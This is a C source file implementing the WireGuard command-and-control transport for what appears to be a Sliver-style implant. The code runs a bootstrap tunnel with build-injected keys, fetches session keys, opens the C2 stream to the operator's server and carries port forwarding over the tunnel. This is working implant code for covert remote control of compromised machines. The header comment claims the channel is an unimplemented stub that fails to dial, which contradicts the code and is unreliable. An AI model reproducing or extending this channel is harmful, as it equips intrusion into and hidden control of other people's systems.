/* src/transport/channel_wg.c - WireGuard C2 channel (STREAM) - seam only.
 *
 * The inside of a WireGuard tunnel is not new work: the Go implant runs the very
 * same pipeline the mTLS channel already implements here
 *
 *   "MUX/1" preface -> yamux -> signed frame (74B minisign + u32 len + envelope)
 *
 * so channel_mtls.c's framing half can be factored out and shared once the
 * device layer exists. What is genuinely missing is the WG side:
 *
 *   1. key exchange bootstrap: the implant dials *TCP* <serverTunIP>:<wgKeyExchange
 *      Port>, runs the WG key exchange and receives per-session private key,
 *      server public key and its tunnel IP (implant/sliver/transports/wireguard
 *      getSessKeys/doKeyExchange). The build already injects what the 0th step
 *      needs: SLIVER_SECRET_WG_IMPLANT_PRIV_KEY / WG_SERVER_PUB_KEY /
 *      WG_PEER_TUN_IP.
 *   2. Noise_IK handshake + transport keys (Curve25519 + ChaCha20Poly1305 +
 *      BLAKE2s), keepalives, and a UDP socket so the implant can speak L3.
 *   3. a minimal IP stack (or a TUN adapter) to carry the TCP stream that yamux
 *      runs on. mbedTLS already ships the primitives for 1/2 (X25519, ChaCha20,
 *      BLAKE2s), so no new dependency is required.
 *
 * None of that is in place yet, so the dial fails with a precise reason rather
 * than silently behaving like mTLS: a build that never checks in is worse than a
 * build that says why.
 */
#include "sliver/channel.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/config.h"
#include "sliver/crypto.h"
#include "sliver/transport.h"
#include "sliver/wg_device.h"
#include "sliver/wg_tcp.h"
#include "sliver/wg_fwd.h"

#include "sliver/log.h"
#include "sliver/platform.h"

typedef struct {
  sliver_wg_device_t dev;
  sliver_wg_tcp_t *tcp;
  sliver_wgfwd_t *fwd; /* wg-portfwd forwarders sharing this tunnel */
  char info[96];
} wg_transport_state_t;

/* Active wg channel TCP connection (one session per process): used by the kill-session
 * graceful shutdown to send FIN before exit. */
static sliver_wg_tcp_t *g_active_tcp = NULL;

void sliver_channel_shutdown_transport(void) {
  sliver_wg_tcp_t *t = g_active_tcp;
  if (t != NULL) {
    sliver_wg_tcp_shutdown(t);
  }
}

static long wg_tr_read(sliver_transport_t *t, void *buf, size_t len) {
  wg_transport_state_t *s = (wg_transport_state_t *)t->state;
  return sliver_wg_tcp_read(s->tcp, buf, len);
}

static long wg_tr_write(sliver_transport_t *t, const void *buf, size_t len) {
  wg_transport_state_t *s = (wg_transport_state_t *)t->state;
  return sliver_wg_tcp_write(s->tcp, buf, len);
}

static void wg_tr_close(sliver_transport_t *t) {
  wg_transport_state_t *s = (wg_transport_state_t *)t->state;
  if (s == NULL) {
    return;
  }
  if (s->fwd != NULL) {
    sliver_wgfwd_destroy(s->fwd);
    s->fwd = NULL;
  }
  if (s->tcp != NULL) {
    if (g_active_tcp == s->tcp) {
      g_active_tcp = NULL;
    }
    sliver_wg_tcp_close(s->tcp);
    s->tcp = NULL;
  }
  sliver_wg_device_close(&s->dev);
}

static const char *wg_tr_version(sliver_transport_t *t) {
  (void)t;
  return "WireGuard";
}

static const char *wg_tr_ciphersuite(sliver_transport_t *t) {
  (void)t;
  return "Noise_IK/ChaCha20-Poly1305";
}

static uint16_t wg_random_local_port(void) {
  uint8_t rb[2];
  if (sliver_random_bytes(rb, sizeof(rb)) != 0) {
    return 0;
  }
  return (uint16_t)(20000u + ((((unsigned)rb[0] << 8) | rb[1]) % 30000u));
}

static void wg_dial_err(char *err, size_t err_len, const char *msg) {
  if (err != NULL && err_len > 0) {
    (void)snprintf(err, err_len, "%s", msg);
  }
}

/* Reads the key-exchange reply (the server writes at most 256 bytes, then closes). */
static void wg_read_key_exchange(sliver_wg_tcp_t *tcp, char *reply, size_t cap, size_t *out_len) {
  size_t total = 0;
  uint64_t deadline = sliver_now_ms() + 5000;
  while (total + 1 < cap && total <= 256) {
    long n = sliver_wg_tcp_read(tcp, reply + total, cap - 1 - total);
    if (n == -2) {
      if (sliver_now_ms() >= deadline) {
        break;
      }
      continue;
    }
    if (n <= 0) {
      break;
    }
    total += (size_t)n;
  }
  reply[total] = 0;
  *out_len = total;
}

/* wg:// STREAM channel: Noise device (UDP) + minimal IPv4/TCP + the shared
 * "MUX/1"/yamux/signed-frame stream pipeline.
 *   1. tunnel with the build-time static WG keys;
 *   2. TCP 100.64.0.1:<keyExchangePort> -> "<priv>|<serverPub>|<tunIP>";
 *   3. rebuild the device with the session keys;
 *   4. TCP 100.64.0.1:<tcpCommsPort> -> channel. */
int sliver_channel_wg_dial(const char *c2_url, const char *host, uint16_t port,
                           const char *age_private_key,
                           const char *server_minisign_pubkey, sliver_channel_t **out,
                           char *err, size_t err_len) {
  const char *priv;
  const char *spub;
  const char *tunip;
  uint32_t local_ip = 0;
  uint32_t remote_ip = 0;
  int kx_port;
  int cm_port;
  char reply[300];
  size_t rlen = 0;
  char new_priv[65];
  char new_pub[65];
  char new_ip[64];
  char perr[160];
  char msg[260];
  sliver_wg_device_t dev;
  sliver_wg_tcp_t *tcp;
  wg_transport_state_t *st;
  sliver_transport_t *tr;

  if (out == NULL) {
    return -1;
  }
  *out = NULL;
  (void)c2_url;
  priv = sliver_config_secret(SLIVER_SECRET_WG_IMPLANT_PRIV_KEY);
  spub = sliver_config_secret(SLIVER_SECRET_WG_SERVER_PUB_KEY);
  tunip = sliver_config_secret(SLIVER_SECRET_WG_PEER_TUN_IP);
  if (priv == NULL || spub == NULL || tunip == NULL || priv[0] == 0 || spub[0] == 0 ||
      tunip[0] == 0) {
    wg_dial_err(err, err_len, "wg: build carries no WireGuard secrets (generate with --wg)");
    return -1;
  }
  if (host == NULL || port == 0) {
    wg_dial_err(err, err_len, "wg: endpoint needs host:port (the wg listener UDP port)");
    return -1;
  }
  if (sliver_wg_parse_ipv4(tunip, &local_ip) != 0 ||
      sliver_wg_parse_ipv4("100.64.0.1", &remote_ip) != 0) {
    wg_dial_err(err, err_len, "wg: invalid tunnel IP in the build configuration");
    return -1;
  }
  kx_port = sliver_config_wg_key_exchange_port();
  cm_port = sliver_config_wg_tcp_comms_port();

  /* 1 + 2: bootstrap tunnel with the static keys, ask for session keys over TCP. */
  perr[0] = 0;
  if (sliver_wg_device_open(&dev, host, port, priv, spub, perr, sizeof(perr)) != 0 ||
      sliver_wg_device_handshake(&dev, 1000, 5, perr, sizeof(perr)) != 0) {
    (void)snprintf(msg, sizeof(msg), "wg: bootstrap tunnel failed: %s",
                   perr[0] != 0 ? perr : "unknown");
    wg_dial_err(err, err_len, msg);
    sliver_wg_device_close(&dev);
    return -1;
  }
  LOG_DEBUG("wg: bootstrap tunnel up, dialing key exchange 100.64.0.1:%d", kx_port);
  tcp = sliver_wg_tcp_connect(&dev, local_ip, wg_random_local_port(), remote_ip,
                              (uint16_t)kx_port, 4000, perr, sizeof(perr));
  if (tcp == NULL) {
    (void)snprintf(msg, sizeof(msg), "wg: key exchange connect failed: %s", perr);
    wg_dial_err(err, err_len, msg);
    sliver_wg_device_close(&dev);
    return -1;
  }
  wg_read_key_exchange(tcp, reply, sizeof(reply), &rlen);
  sliver_wg_tcp_close(tcp);
  sliver_wg_device_close(&dev);
  if (sliver_wg_parse_key_exchange(reply, rlen, new_priv, sizeof(new_priv), new_pub,
                                   sizeof(new_pub), new_ip, sizeof(new_ip), perr,
                                   sizeof(perr)) != 0) {
    (void)snprintf(msg, sizeof(msg), "wg: key exchange response invalid: %s",
                   perr[0] != 0 ? perr : "empty");
    wg_dial_err(err, err_len, msg);
    return -1;
  }
  if (sliver_wg_parse_ipv4(new_ip, &local_ip) != 0) {
    wg_dial_err(err, err_len, "wg: key exchange returned an invalid tunnel IP");
    return -1;
  }

  /* 3 + 4: session tunnel and the C2 TCP stream. */
  perr[0] = 0;
  if (sliver_wg_device_open(&dev, host, port, new_priv, new_pub, perr, sizeof(perr)) != 0 ||
      sliver_wg_device_handshake(&dev, 1000, 5, perr, sizeof(perr)) != 0) {
    (void)snprintf(msg, sizeof(msg), "wg: session tunnel failed: %s",
                   perr[0] != 0 ? perr : "unknown");
    wg_dial_err(err, err_len, msg);
    sliver_wg_device_close(&dev);
    return -1;
  }
  LOG_DEBUG("wg: session tunnel up (%s), dialing comms 100.64.0.1:%d", new_ip, cm_port);
  tcp = sliver_wg_tcp_connect(&dev, local_ip, wg_random_local_port(), remote_ip,
                              (uint16_t)cm_port, 4000, perr, sizeof(perr));
  if (tcp == NULL) {
    (void)snprintf(msg, sizeof(msg), "wg: comms connect failed: %s", perr);
    wg_dial_err(err, err_len, msg);
    sliver_wg_device_close(&dev);
    return -1;
  }
  st = (wg_transport_state_t *)calloc(1, sizeof(*st));
  tr = (sliver_transport_t *)calloc(1, sizeof(*tr));
  if (st == NULL || tr == NULL) {
    free(st);
    free(tr);
    sliver_wg_tcp_close(tcp);
    sliver_wg_device_close(&dev);
    wg_dial_err(err, err_len, "wg: out of memory");
    return -1;
  }
  st->dev = dev;
  st->tcp = tcp;
  g_active_tcp = tcp;
  /* The tcp connection was created against the stack local `dev`; point it at the heap copy
   * that lives as long as the channel. */
  sliver_wg_tcp_set_device(tcp, &st->dev);
  /* wg-portfwd listeners share this tunnel: non-C2 TCP flows are dispatched from the pump. */
  st->fwd = sliver_wgfwd_create(local_ip);
  if (st->fwd != NULL) {
    sliver_wg_tcp_set_spare(tcp, st->fwd, (sliver_wg_tcp_spare_rx_fn)sliver_wgfwd_rx,
                             (sliver_wg_tcp_spare_tick_fn)sliver_wgfwd_tick);
  }
  (void)snprintf(st->info, sizeof(st->info), "WireGuard / Noise_IK");
  tr->read = wg_tr_read;
  tr->write = wg_tr_write;
  tr->close = wg_tr_close;
  tr->version = wg_tr_version;
  tr->ciphersuite = wg_tr_ciphersuite;
  tr->state = st;
  return sliver_channel_stream_from_transport(tr, age_private_key, server_minisign_pubkey, out,
                                              err, err_len);
}

/* ------------------------------------------------------------------------- */
/* Stage A: key-exchange response parser (Go doKeyExchange equivalent)       */
/* ------------------------------------------------------------------------- */

static int wg_is_hex(char c) {
  return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F');
}

/* Strict dotted-quad IPv4 (Go netip.ParseAddr(...).Is4()). */
static int wg_parse_ipv4(const char *s, size_t len) {
  size_t i = 0;
  int part = 0;
  while (i < len && part < 4) {
    size_t start = i;
    unsigned int v = 0;
    while (i < len && s[i] >= '0' && s[i] <= '9') {
      v = v * 10u + (unsigned int)(s[i] - '0');
      if (v > 255u) {
        return 0;
      }
      i++;
    }
    if (i == start) {
      return 0;
    }
    /* no leading zeros like "01" (Go netip rejects them) */
    if (i - start > 1 && s[start] == '0') {
      return 0;
    }
    part++;
    if (part < 4) {
      if (i >= len || s[i] != '.') {
        return 0;
      }
      i++;
    }
  }
  return (part == 4 && i == len) ? 1 : 0;
}

int sliver_wg_parse_key_exchange(const char *buf, size_t len, char *priv_hex, size_t priv_cap,
                                 char *pub_hex, size_t pub_cap, char *tun_ip, size_t ip_cap,
                                 char *err, size_t err_cap) {
  const char *bar1;
  const char *bar2;
  const char *bar3;
  size_t keylen;
  size_t iplen;
  size_t i;

  if (err != NULL && err_cap > 0) {
    err[0] = 0;
  }
  if (buf == NULL) {
    if (err != NULL && err_cap > 0) {
      (void)snprintf(err, err_cap, "empty WireGuard key exchange response");
    }
    return -1;
  }
  if (len > 256) {
    if (err != NULL && err_cap > 0) {
      (void)snprintf(err, err_cap, "WireGuard key exchange response exceeds maximum length");
    }
    return -1;
  }
  bar1 = memchr(buf, '|', len);
  bar2 = bar1 != NULL ? memchr(bar1 + 1, '|', len - (size_t)(bar1 + 1 - buf)) : NULL;
  if (bar1 == NULL || bar2 == NULL) {
    if (err != NULL && err_cap > 0) {
      (void)snprintf(err, err_cap, "invalid WireGuard key exchange response: got %d fields",
                     bar1 == NULL ? 1 : 2);
    }
    return -1;
  }
  bar3 = memchr(bar2 + 1, '|', len - (size_t)(bar2 + 1 - buf));
  if (bar3 != NULL) {
    if (err != NULL && err_cap > 0) {
      (void)snprintf(err, err_cap, "invalid WireGuard key exchange response: got 4 fields");
    }
    return -1;
  }
  keylen = (size_t)(bar1 - buf);
  if (keylen != 64 || (size_t)(bar2 - bar1 - 1) != 64) {
    if (err != NULL && err_cap > 0) {
      (void)snprintf(err, err_cap, "invalid WireGuard key exchange key length");
    }
    return -1;
  }
  for (i = 0; i < 64; ++i) {
    if (!wg_is_hex(buf[i])) {
      if (err != NULL && err_cap > 0) {
        (void)snprintf(err, err_cap, "invalid WireGuard key exchange key 1 encoding");
      }
      return -1;
    }
  }
  for (i = 0; i < 64; ++i) {
    if (!wg_is_hex(bar1[i + 1])) {
      if (err != NULL && err_cap > 0) {
        (void)snprintf(err, err_cap, "invalid WireGuard key exchange key 2 encoding");
      }
      return -1;
    }
  }
  iplen = len - (size_t)(bar2 + 1 - buf);
  if (!wg_parse_ipv4(bar2 + 1, iplen)) {
    if (err != NULL && err_cap > 0) {
      char shown[64];
      size_t n = iplen < sizeof(shown) - 1 ? iplen : sizeof(shown) - 1;
      memcpy(shown, bar2 + 1, n);
      shown[n] = 0;
      (void)snprintf(err, err_cap, "invalid WireGuard key exchange tunnel IP \"%s\"", shown);
    }
    return -1;
  }
  if (priv_hex == NULL || priv_cap < 65 || pub_hex == NULL || pub_cap < 65 || tun_ip == NULL ||
      ip_cap < iplen + 1) {
    if (err != NULL && err_cap > 0) {
      (void)snprintf(err, err_cap, "output buffer too small");
    }
    return -1;
  }
  memcpy(priv_hex, buf, 64);
  priv_hex[64] = 0;
  memcpy(pub_hex, bar1 + 1, 64);
  pub_hex[64] = 0;
  memcpy(tun_ip, bar2 + 1, iplen);
  tun_ip[iplen] = 0;
  return 0;
}
